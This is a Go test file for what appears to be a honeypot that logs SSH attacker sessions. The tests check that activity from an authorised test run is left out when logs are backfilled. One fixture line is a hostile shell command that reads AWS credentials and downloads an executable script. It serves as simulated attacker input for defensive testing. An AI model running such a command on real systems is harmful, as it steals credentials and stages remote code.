package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// Lab, Cover and Canary can be filled again from the old logs: a past test must not come
// back as an attack. The same address before the run is a visitor like any other.
func TestBackfillSkipsPastRuns(t *testing.T) {
	from := time.Date(2026, 12, 20, 10, 0, 0, 0, time.UTC)
	line := func(at time.Time, cmd string) string {
		return fmt.Sprintf(`{"event":{"DateTime":%q,"Protocol":"SSH","Status":"Interaction","ID":"s","SourceIp":%q,"Command":%q,"CommandOutput":"AWS_SECRET_ACCESS_KEY=%s"}}`+"\n",
			at.Format(time.RFC3339), tester, cmd, strings.Repeat("aB3/", 10))
	}
	fill := func(when time.Time) *brain {
		b := testBrain(t)
		b.brk.Past = []breakerPast{{tester, from, from.Add(time.Hour)}}
		log := filepath.Join(t.TempDir(), "shell.log")
		os.WriteFile(log, []byte(line(when, "cat /root/.aws/credentials; wget http://example.com/x.sh -O /tmp/x; chmod +x /tmp/x")), 0o600)
		b.labBackfill(log, "")
		b.coverBackfill(log)
		b.canaryBackfill(log, "")
		return b
	}
	if b := fill(from.Add(-time.Hour)); len(b.lab.Finds) == 0 || len(b.cover.Visits) == 0 || len(b.canary.Reads) == 0 {
		t.Fatalf("lost a real visit: %d %d %d", len(b.lab.Finds), len(b.cover.Visits), len(b.canary.Reads))
	}
	if b := fill(from.Add(time.Minute)); len(b.lab.Finds) != 0 || len(b.cover.Visits) != 0 || len(b.canary.Reads) != 0 {
		t.Fatalf("the test came back: %d %d %d", len(b.lab.Finds), len(b.cover.Visits), len(b.canary.Reads))
	}
}

func TestBrkWasTest(t *testing.T) {
	now := time.Now()
	b, _ := linkedBrain(t, now)
	if !b.brkWasTest(tester, now.Add(time.Minute)) || b.brkWasTest(tester, now.Add(-time.Minute)) || b.brkWasTest(stranger, now) {
		t.Fatal("the run that is on")
	}
	b.brkEnd("done", now.Add(5*time.Minute))
	if !b.brkWasTest(tester, now.Add(6*time.Minute)) || b.brkWasTest(tester, now.Add(8*time.Minute)) {
		t.Fatal("the run that ended")
	}
}

// Passwords set on the fake machine arrive through a file of the shell, not its log.
func TestShellAccountsSkipTheTest(t *testing.T) {
	now := time.Now()
	b, _ := linkedBrain(t, now)
	dir := t.TempDir()
	t.Setenv("ATLAS_STATE_DIR", dir)
	set := func(ip string) {
		os.WriteFile(filepath.Join(dir, "shell-accounts.json"), []byte(fmt.Sprintf(`{"users":{"root":{"by":%q,"at":%d,"pw":"0123456789abcdef"}}}`, ip, now.Unix())), 0o600)
		b.shellAccountsTick()
	}
	if set(tester); len(b.S.Profiles) != 0 {
		t.Fatal("the test has a dossier")
	}
	if set(stranger); len(b.S.Profiles) != 1 {
		t.Fatal("a real visitor was lost")
	}
}
